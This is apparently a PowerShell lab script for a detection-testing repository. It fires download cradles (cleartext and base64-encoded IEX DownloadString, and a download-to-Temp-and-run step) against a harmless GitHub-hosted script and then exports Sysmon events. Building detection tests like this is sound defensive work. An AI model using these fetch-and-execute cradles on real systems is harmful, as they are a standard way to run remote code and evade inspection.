<#
  mtdf_ps_cradle_lab.ps1 - PowerShell download cradles for the two PowerShell detections. LAB VM ONLY.

      powershell -ExecutionPolicy Bypass -File mtdf_ps_cradle_lab.ps1          (about 1 minute)

  Every download fetches lab/mtdf_hello.ps1 from this repository on GitHub: a one-line script that
  prints "MTDF lab". A real public host over HTTPS, a harmless payload.

  Must FIRE (attack):
    P1  cleartext cradle      powershell -Command "IEX (New-Object Net.WebClient).DownloadString('https://...')"
    P2  encoded cradle        the same cradle as powershell -EncodedCommand <base64>   (proves -enc decoding, FIX-5)
    P3  stage to Temp         Invoke-WebRequest -OutFile %TEMP%\mtdf_hello.ps1, then run it
  Must stay SILENT (scope and noise):
    P4  internal cradle       IEX from http://10.255.255.1 (RFC1918: out of scope for these rules by design)
    P5  plain admin download  Invoke-WebRequest of a public page with no execution (truth met, score below threshold)

  Exports Sysmon (EventIDs 1, 3, 11, 22) for the run to ps_cradle_capture.json next to this script.
  Endpoint protection may block a cradle: if a step says BLOCKED, note which protection was on.
#>
$ErrorActionPreference = "Continue"
if (-not (Get-Service -Name Sysmon* -ErrorAction SilentlyContinue)) { Write-Host "Sysmon is not installed." -ForegroundColor Red; exit 1 }

$url   = "https://raw.githubusercontent.com/azdabat/MTDF-Detection-Tests/main/lab/mtdf_hello.ps1"
$start = (Get-Date).AddSeconds(-5)
$ps    = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"

function Step($id, $text, [string]$argv) {   # one string: PowerShell 5.1 does not quote array elements
    Write-Host "$id $text" -ForegroundColor Cyan
    try {
        $p = Start-Process -FilePath $ps -ArgumentList $argv -NoNewWindow -PassThru -Wait -ErrorAction Stop
        Write-Host "    exit code $($p.ExitCode)"
    } catch { Write-Host "    BLOCKED: $($_.Exception.Message)" -ForegroundColor Yellow }
    Start-Sleep -Seconds 2
}

# P1 cleartext cradle
Step "P1" "cleartext cradle" "-NoProfile -Command `"IEX (New-Object Net.WebClient).DownloadString('$url')`""

# P2 the same cradle, encoded (UTF-16LE base64, exactly as -EncodedCommand expects)
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('$url')"))
Step "P2" "encoded cradle" "-NoProfile -EncodedCommand $enc"

# P3 stage to Temp, then run the staged script
$staged = Join-Path $env:TEMP "mtdf_hello.ps1"
Step "P3" "download to Temp and run" "-NoProfile -Command `"Invoke-WebRequest -UseBasicParsing -Uri '$url' -OutFile '$staged'; & '$staged'`""

# P4 internal cradle: non-routable private address, gives up after 5 seconds
Step "P4" "internal cradle (should stay silent)" "-NoProfile -Command `"try { IEX (Invoke-WebRequest -UseBasicParsing -TimeoutSec 5 -Uri 'http://10.255.255.1/x.ps1').Content } catch { 'internal host unreachable, as intended' }`""

# P5 plain admin download: no execution
Step "P5" "plain web request, no execution (should stay silent)" "-NoProfile -Command `"Invoke-WebRequest -UseBasicParsing -Uri 'https://www.powershellgallery.com/' | Out-Null; 'fetched'`""

Remove-Item $staged -Force -ErrorAction SilentlyContinue
Start-Sleep -Seconds 5

$filter = @{ LogName = 'Microsoft-Windows-Sysmon/Operational'; StartTime = $start; EndTime = (Get-Date); Id = 1, 3, 11, 22 }
$rows = Get-WinEvent -FilterHashtable $filter -ErrorAction SilentlyContinue | ForEach-Object {
    $x = [xml]$_.ToXml(); $data = [ordered]@{}
    foreach ($e in $x.Event.EventData.Data) { $data[$e.Name] = $e.'#text' }
    [pscustomobject]@{ EventId = [int]$_.Id; TimeCreated = $_.TimeCreated.ToUniversalTime().ToString('o')
                       Computer = $_.MachineName; RecordId = $_.RecordId; EventData = $data }
}
$arr = @($rows)
$out = Join-Path $PSScriptRoot "ps_cradle_capture.json"
Set-Content -Path $out -Value $(if ($arr.Count) { ConvertTo-Json -InputObject $arr -Depth 8 } else { '[]' }) -Encoding utf8
$psRuns = @($arr | Where-Object { $_.EventId -eq 1 -and $_.EventData.Image -like '*\powershell.exe' }).Count
Write-Host ("Exported {0} Sysmon events -> {1}  ({2} powershell.exe starts; expect at least 5)" -f $arr.Count, $out, $psRuns) -ForegroundColor Green
